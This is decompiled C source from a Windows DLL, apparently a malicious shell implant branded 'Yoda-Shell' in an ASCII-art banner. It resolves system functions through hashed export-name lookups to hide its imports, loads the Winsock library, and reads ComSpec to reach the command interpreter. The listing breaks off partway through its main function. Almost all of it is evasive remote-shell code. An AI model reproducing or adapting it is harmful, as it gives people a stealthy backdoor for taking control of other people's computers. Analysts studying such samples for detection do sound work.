#include <intrin.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>

typedef uint8_t _BYTE;
typedef uint16_t _WORD;
typedef uint32_t _DWORD;
typedef uint64_t _QWORD;
typedef uint64_t code(); // a function reached through an address: what it takes is not known

typedef struct struct_3 struct_3;
typedef struct struct_9 struct_9;
typedef struct struct_13 struct_13;

#pragma pack(push, 1)
struct struct_3 { // 88 bytes
  struct_3 *f_0;
  unsigned __int8 unknown_8[24];
  void *f_20;
  unsigned __int8 unknown_28[34];
  unsigned __int16 f_4a;
  unsigned __int8 unknown_4c[4];
  char *f_50;
};

struct struct_9 { // 88 bytes
  struct_9 *f_0;
  unsigned __int8 unknown_8[24];
  void *f_20;
  unsigned __int8 unknown_28[34];
  unsigned __int16 f_4a;
  unsigned __int8 unknown_4c[4];
  char *f_50;
};

struct struct_13 { // 88 bytes
  struct_13 *f_0;
  unsigned __int8 unknown_8[24];
  void *f_20;
  unsigned __int8 unknown_28[34];
  unsigned __int16 f_4a;
  unsigned __int8 unknown_4c[4];
  char *f_50;
};

#pragma pack(pop)

static unsigned long long second_result; // the second value a function gives back, in rdx
static void UNRECOVERED_here(void) { for (;;) __debugbreak(); }
void *memcpy(void *, const void *, size_t);
#ifndef GIVE_SECOND
#define GIVE_SECOND(x) (second_result = (x))
#endif
#ifndef SECOND_GIVEN
#define SECOND_GIVEN() second_result
#endif
#ifndef UNRECOVERED
#define UNRECOVERED() UNRECOVERED_here() // what the program does there is not known: it stops
#endif

void sub_18000853f();
void sub_180032701();
void sub_18003cede();
void sub_1800445ad();
void sub_18004f60e();
void sub_180050caf();
void sub_18000548f();
void sub_18000ea83();
void sub_180012a23();
void sub_18001ae91();
void sub_18001b9d7();
void sub_180021fba();
void sub_18003cd09();
void sub_1800416a6();
void sub_18004db3c();
void sub_1800522a9();
void sub_1800646c2();

// function at 0x853f, read from the machine it runs on
// a way not written: code nobody can read, at 0x2f783
// a way not written: code nobody can read, at 0x5fb07
// a way not written: code nobody can read, at 0x306b1
// a way not written: code nobody can read, at 0x61abe
// a way not written: code nobody can read, at 0x490f5
// a way not written: code nobody can read, at 0xc50e
// a way not written: code nobody can read, at 0x1fbca
// a way not written: code nobody can read, at 0x1385c
// a way not written: code nobody can read, at 0x1131e
// a way not written: code nobody can read, at 0x1adea
// a way not written: it goes where nobody can say, at 0x6080b
// a way not written: code nobody can read, at 0x47db7
// a way not written: code nobody can read, at 0x58144

static int part1_FUN_18000853f(struct_3 *a1, unsigned __int8 *a2, unsigned __int8 **a3)
{
  unsigned __int8 v1;
  __int64 v2;
  unsigned __int8 *v3;
  int v4;
  unsigned __int8 *v5;

  v1 = *a2;
  v2 = a1->f_4a;
  v3 = (_BYTE *)a1->f_50;
  v4 = 0;
  while (true) {
    if ((char)*v3 < 'a') {
      v1 = *v3;
    }
    else {
      v1 = (unsigned __int8)(*v3 - 32);
    }
    if (v2 == 1) {
      break;
    }
    v2--;
    v3++;
    v4 = (((unsigned int)v4 << 22 | (unsigned int)v4 >> 10) << 29 | ((unsigned int)v4 << 22 | (unsigned int)v4 >> 10) >> 3) + (unsigned int)v1;
  }
  v5 = (_BYTE *)a1->f_20;
  *a2 = v1;
  *a3 = v5;
  return v4;
}


static int part2_FUN_18000853f(_BYTE *a1, __int64 a2, unsigned int a3)
{
  unsigned __int8 *v1;
  int v2;

  v1 = a1 + *(_DWORD *)(a1 + (a2 * 4 + (unsigned __int64)a3) - 4);
  v2 = 0;
  while (*v1 != 0) {
    v2 = (((unsigned int)v2 << 24 | (unsigned int)v2 >> 8) << 27 | ((unsigned int)v2 << 24 | (unsigned int)v2 >> 8) >> 5) + (unsigned int)*v1;
    v1++;
  }
  return v2;
}


void sub_18000853f(_QWORD a1, _QWORD a2, _QWORD a3, _QWORD a4)
{
  typedef struct {
    __int64 f_0;
    __int64 f_8;
    __int64 f_10;
    __int64 f_18;
    __int64 f_20;
    __int64 f_28;
    __int64 f_30;
    __int64 f_38;
    __int64 f_40;
    __int64 f_48;
    unsigned __int8 unknown_50[32];
    __int64 f_70;
    int f_78;
    unsigned __int8 unknown_7c[2044];
    int f_878;
    unsigned __int8 unknown_87c[4];
    __int64 f_880;
    int f_888;
    unsigned __int8 unknown_88c[4];
    __int64 f_890;
    __int64 f_898;
    unsigned __int8 unknown_8a0[32];
    int f_8c0;
    unsigned __int8 unknown_8c4[20];
    unsigned __int16 f_8d8;
    unsigned __int16 f_8da;
    int f_8dc;
    unsigned __int8 unknown_8e0[1144];
  } LocalFrame;
  void **v1;
  struct_3 *v2;
  int v3;
  unsigned __int8 v4;
  unsigned __int8 *v5;
  unsigned int v6;
  unsigned int v7;
  unsigned __int8 *v8;
  int *v9;
  int *v10;
  unsigned int v11;
  __int64 v12;
  int v13;
  unsigned __int8 *v14;
  int *v15;
  int *v16;
  int *v17;
  __int64 v18;
  void **v19;
  struct_3 *v20;
  int v21;
  unsigned __int8 v22;
  unsigned __int8 *v23;
  unsigned int v24;
  unsigned int v25;
  unsigned __int8 *v26;
  int *v27;
  int *v28;
  unsigned int v29;
  __int64 v30;
  int v31;
  unsigned __int8 *v32;
  int *v33;
  int *v34;
  int *v35;
  __int64 v36;
  __int64 v37;
  __int64 v38;
  void **v39;
  struct_3 *v40;
  int v41;
  unsigned __int8 v42;
  unsigned __int8 *v43;
  unsigned int v44;
  unsigned int v45;
  unsigned __int8 *v46;
  int *v47;
  int *v48;
  unsigned int v49;
  __int64 v50;
  int v51;
  unsigned __int8 *v52;
  int *v53;
  int *v54;
  int *v55;
  __int64 v56;
  __int64 v57;
  __int64 v58;
  void **v59;
  struct_3 *v60;
  int v61;
  unsigned __int8 v62;
  unsigned __int8 *v63;
  unsigned int v64;
  unsigned int v65;
  unsigned __int8 *v66;
  int *v67;
  int *v68;
  unsigned int v69;
  __int64 v70;
  int v71;
  unsigned __int8 *v72;
  int *v73;
  int *v74;
  int *v75;
  __int64 v76;
  __int64 v77;
  __int64 v78;
  void **v79;
  struct_3 *v80;
  int v81;
  unsigned __int8 v82;
  unsigned __int8 *v83;
  unsigned int v84;
  unsigned int v85;
  unsigned __int8 *v86;
  int *v87;
  int *v88;
  unsigned int v89;
  __int64 v90;
  int v91;
  unsigned __int8 *v92;
  int *v93;
  int *v94;
  int *v95;
  __int64 v96;
  __int64 v97;
  __int64 v98;
  void **v99;
  struct_3 *v100;
  int v101;
  unsigned __int8 v102;
  unsigned __int8 *v103;
  unsigned int v104;
  unsigned int v105;
  unsigned __int8 *v106;
  int *v107;
  int *v108;
  unsigned int v109;
  __int64 v110;
  int v111;
  unsigned __int8 *v112;
  int *v113;
  int *v114;
  int *v115;
  __int64 v116;
  __int64 v117;
  __int64 v118;
  void **v119;
  struct_3 *v120;
  int v121;
  unsigned __int8 v122;
  unsigned __int8 *v123;
  unsigned int v124;
  unsigned int v125;
  unsigned __int8 *v126;
  int *v127;
  int *v128;
  unsigned int v129;
  __int64 v130;
  int v131;
  unsigned __int8 *v132;
  int *v133;
  int *v134;
  int *v135;
  __int64 v136;
  __int64 v137;
  __int64 v138;
  void **v139;
  struct_3 *v140;
  int v141;
  unsigned __int8 v142;
  unsigned __int8 *v143;
  unsigned int v144;
  unsigned int v145;
  unsigned __int8 *v146;
  int *v147;
  int *v148;
  unsigned int v149;
  __int64 v150;
  int v151;
  unsigned __int8 *v152;
  int *v153;
  int *v154;
  int *v155;
  __int64 v156;
  __int64 v157;
  __int64 v158;
  void **v159;
  struct_3 *v160;
  int v161;
  unsigned __int8 v162;
  unsigned __int8 *v163;
  unsigned int v164;
  unsigned int v165;
  unsigned __int8 *v166;
  int *v167;
  int *v168;
  unsigned int v169;
  __int64 v170;
  int v171;
  unsigned __int8 *v172;
  int *v173;
  int *v174;
  int *v175;
  __int64 v176;
  __int64 v177;
  __int64 v178;
  void **v179;
  struct_3 *v180;
  int v181;
  unsigned __int8 v182;
  unsigned __int8 *v183;
  unsigned int v184;
  unsigned int v185;
  unsigned __int8 *v186;
  int *v187;
  int *v188;
  unsigned int v189;
  __int64 v190;
  int v191;
  unsigned __int8 *v192;
  int *v193;
  int *v194;
  int *v195;
  __int64 v196;
  __int64 v197;
  __int64 v198;
  void **v199;
  struct_3 *v200;
  int v201;
  unsigned __int8 v202;
  unsigned __int8 *v203;
  unsigned int v204;
  unsigned int v205;
  unsigned __int8 *v206;
  int *v207;
  int *v208;
  unsigned int v209;
  __int64 v210;
  int v211;
  unsigned __int8 *v212;
  int *v213;
  int *v214;
  int *v215;
  __int64 v216;
  void **v217;
  struct_3 *v218;
  int v219;
  unsigned __int8 v220;
  unsigned __int8 *v221;
  unsigned int v222;
  unsigned int v223;
  unsigned __int8 *v224;
  int *v225;
  int *v226;
  unsigned int v227;
  __int64 v228;
  int v229;
  unsigned __int8 *v230;
  int *v231;
  int *v232;
  int *v233;
  __int64 v234;
  void **v235;
  struct_3 *v236;
  int v237;
  unsigned __int8 v238;
  unsigned __int8 *v239;
  unsigned int v240;
  unsigned int v241;
  unsigned __int8 *v242;
  int *v243;
  int *v244;
  unsigned int v245;
  __int64 v246;
  int v247;
  unsigned __int8 *v248;
  int *v249;
  int *v250;
  int *v251;
  void **v252;
  struct_3 *v253;
  int v254;
  unsigned __int8 v255;
  unsigned __int8 *v256;
  unsigned int v257;
  unsigned int v258;
  unsigned __int8 *v259;
  int *v260;
  int *v261;
  unsigned int v262;
  __int64 v263;
  int v264;
  unsigned __int8 *v265;
  int *v266;
  int *v267;
  int *v268;
  __int64 v269;
  __int64 v270;
  void **v271;
  struct_3 *v272;
  int v273;
  unsigned __int8 v274;
  unsigned __int8 *v275;
  unsigned int v276;
  unsigned int v277;
  unsigned __int8 *v278;
  int *v279;
  int *v280;
  unsigned int v281;
  __int64 v282;
  int v283;
  LocalFrame frame;

  frame.f_8c0 = 0;
  memcpy((char *)((__int64)&frame + 0x88),"ws2_32.dll", 11);
  memcpy((char *)((__int64)&frame + 0x98),"user32.dll", 11);
  memcpy((char *)((__int64)&frame + 0x80),"ComSpec", 8);
  memcpy((char *)((__int64)&frame + 0xa8),"SYSTEMROOT", 11);
  memcpy((char *)((__int64)&frame + 0xc0),"                   ____                  \r\n                _.' :", 64);
  memcpy((char *)((__int64)&frame + 0x100),"  `._               \r\n            .-.'`.  ;   .'`.-.           \r", 64);
  memcpy((char *)((__int64)&frame + 0x140),"\n   __      / : ___\\ ;  /___ ; \\      __  \r\n ,'_ \"\"--.:__;\".-.\";", 64);
  memcpy((char *)((__int64)&frame + 0x180),": :\".-.\":__;.--\"\" _`,\r\n :' `.t\"\"--.. '<@.`;_  ',@>` ..--\"\"j.' `;", 64);
  memcpy((char *)((__int64)&frame + 0x1c0),"\r\n      `:-.._J '-.-'L__ `-- ' L_..-;'     \r\n        \"-.__ ;  .-", 64);
  memcpy((char *)((__int64)&frame + 0x200),"\"  \"-.  : __.-\"       \r\n            L ' /.------.\\ ' J          ", 64);
  memcpy((char *)((__int64)&frame + 0x240)," \r\n             \"-.   \"--\"   .-\"            \r\n            __.l\"-", 64);
  memcpy((char *)((__int64)&frame + 0x280),":_JL_;-\";.__           \r\n         .-j/'.;  ;\"\"\"\"  / .'\\\"-.      ", 64);
  memcpy((char *)((__int64)&frame + 0x2c0),"  \r\n       .' /:`. \"-.:     .-\" .';  `.      \r\n    .-\"  / ;  \"-.", 64);
  memcpy((char *)((__int64)&frame + 0x300)," \"-..-\" .-\"  :    \"-.   \r\n .+\"-.  : :      \"-.__.-\"      ;-._   ", 64);
  memcpy((char *)((__int64)&frame + 0x340),"\\  \r\n ; \\  `.; ;                    : : \"+. ; \r\n :  ;   ; ;     ", 64);
  memcpy((char *)((__int64)&frame + 0x380),"               : ;  : \\: \r\n ;  :   ; :                    ;:   ;", 64);
  memcpy((char *)((__int64)&frame + 0x3c0),"  : \r\n: \\  ;  :  ;                  : ;  /  :: \r\n;  ; :   ; :   ", 64);
  memcpy((char *)((__int64)&frame + 0x400),"               ;   :   ;: \r\n:  :  ;  :  ;                : :  ; ", 64);
  memcpy((char *)((__int64)&frame + 0x440)," : ; \r\n;\\    :   ; :                ; ;     ; ; \r\n: `.\"-;   :  ;", 64);
  memcpy((char *)((__int64)&frame + 0x480),"              :  ;    /  ; \r\n ;    -:   ; :              ;  : .-", 64);
  memcpy((char *)((__int64)&frame + 0x4c0),"\"   : \r\n :\\     \\  :  ;            : \\.-\"      : \r\n  ;`.    \\  ;", 64);
  memcpy((char *)((__int64)&frame + 0x500)," :            ;.'_..--  / ; \r\n  :  \"-.  \"-:  ;          :/.\"    ", 64);
  memcpy((char *)((__int64)&frame + 0x540),"  .'  :\r\n   \\         \\ :          ;/  __        :\r\n    \\       ", 64);
  memcpy((char *)((__int64)&frame + 0x580),".-`.\\        /t-\"\"  \":-+.   :\r\n     `.  .-\"    `l    __/ /`. :  ", 64);
  memcpy((char *)((__int64)&frame + 0x5c0),"; ; \\  ;\r\n       \\   .-\" .-\"-.-\"  .' .'j \\  /   ;/ \r\n        \\ /", 64);
  memcpy((char *)((__int64)&frame + 0x600)," .-\"   /.     .'.' ;_:'    ;  \r\n         :-\"\"-.`./-.'     /    `", 64);
  memcpy((char *)((__int64)&frame + 0x640),".___.'   \r\n               \\ `t  ._  /            \r\n             ", 64);
  memcpy((char *)((__int64)&frame + 0x680),"   \"-.t-._:'                \r\n\r\n __     _____      _            ", 64);
  memcpy((char *)((__int64)&frame + 0x6c0),"  _____ _          _ _ \r\n \\ \\   / / _ \\    | |            / ____", 64);
  memcpy((char *)((__int64)&frame + 0x700),"| |        | | |\r\n  \\ \\_/ / | | | __| | __ _ _____| (___ | |__  ", 64);
  memcpy((char *)((__int64)&frame + 0x740)," ___| | |\r\n   \\   /| | | |/ _` |/ _` |______\\___ \\| '_ \\ / _ \\ |", 64);
  memcpy((char *)((__int64)&frame + 0x780)," |\r\n    | | | |_| | (_| | (_| |      ____) | | | |  __/ | |\r\n   ", 64);
  memcpy((char *)((__int64)&frame + 0x7c0)," |_|  \\___/ \\__,_|\\__,_|     |_____/|_| |_|\\___|_|_|\r\n          ", 64);
  memcpy((char *)((__int64)&frame + 0x800),"                                             \r\n                 ", 64);
  memcpy((char *)((__int64)&frame + 0x840),"                                      \r\n", 41);
  frame.f_890 = 0;
  frame.f_898 = 0;
  sub_180050caf((__int64)&frame + 0x88);
  v1 = (void **)SECOND_GIVEN();
  v2 = *(void **)((__int64)v1[3] + 0x20);
  while (true) {
    v3 = part1_FUN_18000853f(v2,&v4,&v5);
    v6 = *(_DWORD *)(v5 + 60);
    if (*(_WORD *)(v5 + (unsigned __int64)v6 + 24) == 523) {
      v7 = *(_DWORD *)(v5 + (unsigned __int64)v6 + 136);
      if (v7 != 0) {
        v8 = v5 + v7;
        v9 = (int *)(v8 + 24);
        v10 = (int *)(v8 + 32);
        v11 = (unsigned int)*v10;
        for (v12 = (unsigned int)*v9; v12 != 0; v12--) {
          v13 = part2_FUN_18000853f(v5, v12, v11);
          if ((((unsigned int)v13 << 24 | (unsigned int)v13 >> 8) << 27 | ((unsigned int)v13 << 24 | (unsigned int)v13 >> 8) >> 5) + ((((unsigned int)v3 << 22 | (unsigned int)v3 >> 10) << 29 | ((unsigned int)v3 << 22 | (unsigned int)v3 >> 10) >> 3) + (unsigned int)v4) == 0x726774c) {
            goto LABEL_180044870;
          }
        }
      }
    }
    v2 = v2->f_0;
  }
LABEL_180044870:
  v14 = v5 + v7;
  v15 = (int *)(v14 + 36);
  v16 = (int *)(v14 + 28);
  v17 = (int *)(v5 + (((unsigned __int64)v12 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v5 + (v12 * 2 + (unsigned __int64)(unsigned int)*v15) - 2)) * 4 + (unsigned __int64)(unsigned int)*v16));
  v18 = (*(code *)(__int64)(v5 + (unsigned __int64)(unsigned int)*v17))(0, 0, a3, a4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  frame.f_890 = v18;
  sub_180050caf((__int64)&frame + 0x98);
  v19 = (void **)SECOND_GIVEN();
  v20 = *(void **)((__int64)v19[3] + 0x20);
  while (true) {
    v21 = part1_FUN_18000853f(v20,&v22,&v23);
    v24 = *(_DWORD *)(v23 + 60);
    if (*(_WORD *)(v23 + (unsigned __int64)v24 + 24) == 523) {
      v25 = *(_DWORD *)(v23 + (unsigned __int64)v24 + 136);
      if (v25 != 0) {
        v26 = v23 + v25;
        v27 = (int *)(v26 + 24);
        v28 = (int *)(v26 + 32);
        v29 = (unsigned int)*v28;
        for (v30 = (unsigned int)*v27; v30 != 0; v30--) {
          v31 = part2_FUN_18000853f(v23, v30, v29);
          if ((((unsigned int)v31 << 24 | (unsigned int)v31 >> 8) << 27 | ((unsigned int)v31 << 24 | (unsigned int)v31 >> 8) >> 5) + ((((unsigned int)v21 << 22 | (unsigned int)v21 >> 10) << 29 | ((unsigned int)v21 << 22 | (unsigned int)v21 >> 10) >> 3) + (unsigned int)v22) == 0x726774c) {
            goto LAB_180044870_33;
          }
        }
      }
    }
    v20 = v20->f_0;
  }
LAB_180044870_33:
  v32 = v23 + v25;
  v33 = (int *)(v32 + 36);
  v34 = (int *)(v32 + 28);
  v35 = (int *)(v23 + (((unsigned __int64)v30 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v23 + (v30 * 2 + (unsigned __int64)(unsigned int)*v33) - 2)) * 4 + (unsigned __int64)(unsigned int)*v34));
  v36 = (*(code *)(__int64)(v23 + (unsigned __int64)(unsigned int)*v35))(0, 0, 0, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v37 = frame.f_10;
  v38 = frame.f_18;
  frame.f_898 = v36;
  if (frame.f_890 == 0) {
    UNRECOVERED();
  }
  if (v36 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v38;
  frame.f_10 = v37;
  sub_180050caf(0);
  v39 = (void **)SECOND_GIVEN();
  v40 = *(void **)((__int64)v39[3] + 0x20);
  while (true) {
    v41 = part1_FUN_18000853f(v40,&v42,&v43);
    v44 = *(_DWORD *)(v43 + 60);
    if (*(_WORD *)(v43 + (unsigned __int64)v44 + 24) == 523) {
      v45 = *(_DWORD *)(v43 + (unsigned __int64)v44 + 136);
      if (v45 != 0) {
        v46 = v43 + v45;
        v47 = (int *)(v46 + 24);
        v48 = (int *)(v46 + 32);
        v49 = (unsigned int)*v48;
        for (v50 = (unsigned int)*v47; v50 != 0; v50--) {
          v51 = part2_FUN_18000853f(v43, v50, v49);
          if ((((unsigned int)v51 << 24 | (unsigned int)v51 >> 8) << 27 | ((unsigned int)v51 << 24 | (unsigned int)v51 >> 8) >> 5) + ((((unsigned int)v41 << 22 | (unsigned int)v41 >> 10) << 29 | ((unsigned int)v41 << 22 | (unsigned int)v41 >> 10) >> 3) + (unsigned int)v42) == -0x1aac5ba8) {
            goto LAB_180044870_53;
          }
        }
      }
    }
    v40 = v40->f_0;
  }
LAB_180044870_53:
  v52 = v43 + v45;
  v53 = (int *)(v52 + 36);
  v54 = (int *)(v52 + 28);
  v55 = (int *)(v43 + (((unsigned __int64)v50 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v43 + (v50 * 2 + (unsigned __int64)(unsigned int)*v53) - 2)) * 4 + (unsigned __int64)(unsigned int)*v54));
  v56 = (*(code *)(__int64)(v43 + (unsigned __int64)(unsigned int)*v55))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v57 = frame.f_10;
  v58 = frame.f_18;
  frame.f_70 = v56;
  if (v56 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  sub_18004f60e();
  frame.f_18 = v58;
  frame.f_10 = v57;
  sub_180050caf(0);
  v59 = (void **)SECOND_GIVEN();
  v60 = *(void **)((__int64)v59[3] + 0x20);
  while (true) {
    v61 = part1_FUN_18000853f(v60,&v62,&v63);
    v64 = *(_DWORD *)(v63 + 60);
    if (*(_WORD *)(v63 + (unsigned __int64)v64 + 24) == 523) {
      v65 = *(_DWORD *)(v63 + (unsigned __int64)v64 + 136);
      if (v65 != 0) {
        v66 = v63 + v65;
        v67 = (int *)(v66 + 24);
        v68 = (int *)(v66 + 32);
        v69 = (unsigned int)*v68;
        for (v70 = (unsigned int)*v67; v70 != 0; v70--) {
          v71 = part2_FUN_18000853f(v63, v70, v69);
          if ((((unsigned int)v71 << 24 | (unsigned int)v71 >> 8) << 27 | ((unsigned int)v71 << 24 | (unsigned int)v71 >> 8) >> 5) + ((((unsigned int)v61 << 22 | (unsigned int)v61 >> 10) << 29 | ((unsigned int)v61 << 22 | (unsigned int)v61 >> 10) >> 3) + (unsigned int)v62) == -0x1aac5ba8) {
            goto LAB_180044870_71;
          }
        }
      }
    }
    v60 = v60->f_0;
  }
LAB_180044870_71:
  v72 = v63 + v65;
  v73 = (int *)(v72 + 36);
  v74 = (int *)(v72 + 28);
  v75 = (int *)(v63 + (((unsigned __int64)v70 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v63 + (v70 * 2 + (unsigned __int64)(unsigned int)*v73) - 2)) * 4 + (unsigned __int64)(unsigned int)*v74));
  v76 = (*(code *)(__int64)(v63 + (unsigned __int64)(unsigned int)*v75))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v77 = frame.f_10;
  v78 = frame.f_18;
  *(__int64 *)(frame.f_70 + 48) = v76;
  if (v76 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v78;
  frame.f_10 = v77;
  sub_180050caf(0);
  v79 = (void **)SECOND_GIVEN();
  v80 = *(void **)((__int64)v79[3] + 0x20);
  while (true) {
    v81 = part1_FUN_18000853f(v80,&v82,&v83);
    v84 = *(_DWORD *)(v83 + 60);
    if (*(_WORD *)(v83 + (unsigned __int64)v84 + 24) == 523) {
      v85 = *(_DWORD *)(v83 + (unsigned __int64)v84 + 136);
      if (v85 != 0) {
        v86 = v83 + v85;
        v87 = (int *)(v86 + 24);
        v88 = (int *)(v86 + 32);
        v89 = (unsigned int)*v88;
        for (v90 = (unsigned int)*v87; v90 != 0; v90--) {
          v91 = part2_FUN_18000853f(v83, v90, v89);
          if ((((unsigned int)v91 << 24 | (unsigned int)v91 >> 8) << 27 | ((unsigned int)v91 << 24 | (unsigned int)v91 >> 8) >> 5) + ((((unsigned int)v81 << 22 | (unsigned int)v81 >> 10) << 29 | ((unsigned int)v81 << 22 | (unsigned int)v81 >> 10) >> 3) + (unsigned int)v82) == -0x1aac5ba8) {
            goto LAB_180044870_89;
          }
        }
      }
    }
    v80 = v80->f_0;
  }
LAB_180044870_89:
  v92 = v83 + v85;
  v93 = (int *)(v92 + 36);
  v94 = (int *)(v92 + 28);
  v95 = (int *)(v83 + (((unsigned __int64)v90 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v83 + (v90 * 2 + (unsigned __int64)(unsigned int)*v93) - 2)) * 4 + (unsigned __int64)(unsigned int)*v94));
  v96 = (*(code *)(__int64)(v83 + (unsigned __int64)(unsigned int)*v95))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v97 = frame.f_10;
  v98 = frame.f_18;
  *(__int64 *)(frame.f_70 + 56) = v96;
  if (v96 == 0) {
    UNRECOVERED();
  }
  frame.f_18 = v98;
  frame.f_10 = v97;
  sub_180050caf(0);
  v99 = (void **)SECOND_GIVEN();
  v100 = *(void **)((__int64)v99[3] + 0x20);
  while (true) {
    v101 = part1_FUN_18000853f(v100,&v102,&v103);
    v104 = *(_DWORD *)(v103 + 60);
    if (*(_WORD *)(v103 + (unsigned __int64)v104 + 24) == 523) {
      v105 = *(_DWORD *)(v103 + (unsigned __int64)v104 + 136);
      if (v105 != 0) {
        v106 = v103 + v105;
        v107 = (int *)(v106 + 24);
        v108 = (int *)(v106 + 32);
        v109 = (unsigned int)*v108;
        for (v110 = (unsigned int)*v107; v110 != 0; v110--) {
          v111 = part2_FUN_18000853f(v103, v110, v109);
          if ((((unsigned int)v111 << 24 | (unsigned int)v111 >> 8) << 27 | ((unsigned int)v111 << 24 | (unsigned int)v111 >> 8) >> 5) + ((((unsigned int)v101 << 22 | (unsigned int)v101 >> 10) << 29 | ((unsigned int)v101 << 22 | (unsigned int)v101 >> 10) >> 3) + (unsigned int)v102) == -0x1aac5ba8) {
            goto LAB_180044870_107;
          }
        }
      }
    }
    v100 = v100->f_0;
  }
LAB_180044870_107:
  v112 = v103 + v105;
  v113 = (int *)(v112 + 36);
  v114 = (int *)(v112 + 28);
  v115 = (int *)(v103 + (((unsigned __int64)v110 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v103 + (v110 * 2 + (unsigned __int64)(unsigned int)*v113) - 2)) * 4 + (unsigned __int64)(unsigned int)*v114));
  v116 = (*(code *)(__int64)(v103 + (unsigned __int64)(unsigned int)*v115))(0, 0, 4096, 4, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v117 = frame.f_10;
  v118 = frame.f_18;
  *(__int64 *)(frame.f_70 + 80) = v116;
  if (v116 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_18 = v118;
  frame.f_10 = v117;
  sub_180050caf((unsigned __int64)v116 & 0xffffffffffff0000ULL | (unsigned __int64)514);
  v119 = (void **)SECOND_GIVEN();
  v120 = *(void **)((__int64)v119[3] + 0x20);
  while (true) {
    v121 = part1_FUN_18000853f(v120,&v122,&v123);
    v124 = *(_DWORD *)(v123 + 60);
    if (*(_WORD *)(v123 + (unsigned __int64)v124 + 24) == 523) {
      v125 = *(_DWORD *)(v123 + (unsigned __int64)v124 + 136);
      if (v125 != 0) {
        v126 = v123 + v125;
        v127 = (int *)(v126 + 24);
        v128 = (int *)(v126 + 32);
        v129 = (unsigned int)*v128;
        for (v130 = (unsigned int)*v127; v130 != 0; v130--) {
          v131 = part2_FUN_18000853f(v123, v130, v129);
          if ((((unsigned int)v131 << 24 | (unsigned int)v131 >> 8) << 27 | ((unsigned int)v131 << 24 | (unsigned int)v131 >> 8) >> 5) + ((((unsigned int)v121 << 22 | (unsigned int)v121 >> 10) << 29 | ((unsigned int)v121 << 22 | (unsigned int)v121 >> 10) >> 3) + (unsigned int)v122) == 0x6b8029) {
            goto LAB_180044870_125;
          }
        }
      }
    }
    v120 = v120->f_0;
  }
LAB_180044870_125:
  v132 = v123 + v125;
  v133 = (int *)(v132 + 36);
  v134 = (int *)(v132 + 28);
  v135 = (int *)(v123 + (((unsigned __int64)v130 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v123 + (v130 * 2 + (unsigned __int64)(unsigned int)*v133) - 2)) * 4 + (unsigned __int64)(unsigned int)*v134));
  v136 = (*(code *)(__int64)(v123 + (unsigned __int64)(unsigned int)*v135))(0, 0, 4096, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v137 = frame.f_10;
  v138 = frame.f_18;
  if ((int)v136 != 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_878 = 24;
  frame.f_888 = 1;
  frame.f_880 = 0;
  frame.f_18 = v138;
  frame.f_10 = v137;
  sub_180050caf(frame.f_70 + 24);
  v139 = (void **)SECOND_GIVEN();
  v140 = *(void **)((__int64)v139[3] + 0x20);
  while (true) {
    v141 = part1_FUN_18000853f(v140,&v142,&v143);
    v144 = *(_DWORD *)(v143 + 60);
    if (*(_WORD *)(v143 + (unsigned __int64)v144 + 24) == 523) {
      v145 = *(_DWORD *)(v143 + (unsigned __int64)v144 + 136);
      if (v145 != 0) {
        v146 = v143 + v145;
        v147 = (int *)(v146 + 24);
        v148 = (int *)(v146 + 32);
        v149 = (unsigned int)*v148;
        for (v150 = (unsigned int)*v147; v150 != 0; v150--) {
          v151 = part2_FUN_18000853f(v143, v150, v149);
          if ((((unsigned int)v151 << 24 | (unsigned int)v151 >> 8) << 27 | ((unsigned int)v151 << 24 | (unsigned int)v151 >> 8) >> 5) + ((((unsigned int)v141 << 22 | (unsigned int)v141 >> 10) << 29 | ((unsigned int)v141 << 22 | (unsigned int)v141 >> 10) >> 3) + (unsigned int)v142) == 0xeafcf3e) {
            goto LAB_180044870_142;
          }
        }
      }
    }
    v140 = v140->f_0;
  }
LAB_180044870_142:
  v152 = v143 + v145;
  v153 = (int *)(v152 + 36);
  v154 = (int *)(v152 + 28);
  v155 = (int *)(v143 + (((unsigned __int64)v150 - 1 & 0xffffffffffff0000ULL | (unsigned __int64)*(_WORD *)(v143 + (v150 * 2 + (unsigned __int64)(unsigned int)*v153) - 2)) * 4 + (unsigned __int64)(unsigned int)*v154));
  v156 = (*(code *)(__int64)(v143 + (unsigned __int64)(unsigned int)*v155))(0, 0,(__int64)&frame + 0x878, 0, frame.f_10, frame.f_18, frame.f_20, frame.f_28, frame.f_30, frame.f_38, frame.f_40, frame.f_48);
  v157 = frame.f_10;
  v158 = frame.f_18;
  if ((int)v156 == 0) {
    UNRECOVERED();
  }
  sub_1800445ad();
  frame.f_878 = 24;
  frame.f_888 = 1;
  frame.f_880 = 0;
  frame.f_18 = v158;
  frame.f_10 = v157;
  sub_180050caf(frame.f_70 + 16);
  v159 = (void **)SECOND_GIVEN();
  v160 = *(void **)((__int64)v159[3] + 0x20);
  while (true) {
    v161 = part1_FUN_18000853f(v160,&v162,&v163);
    v164 = *(_DWORD *)(v163 + 60);
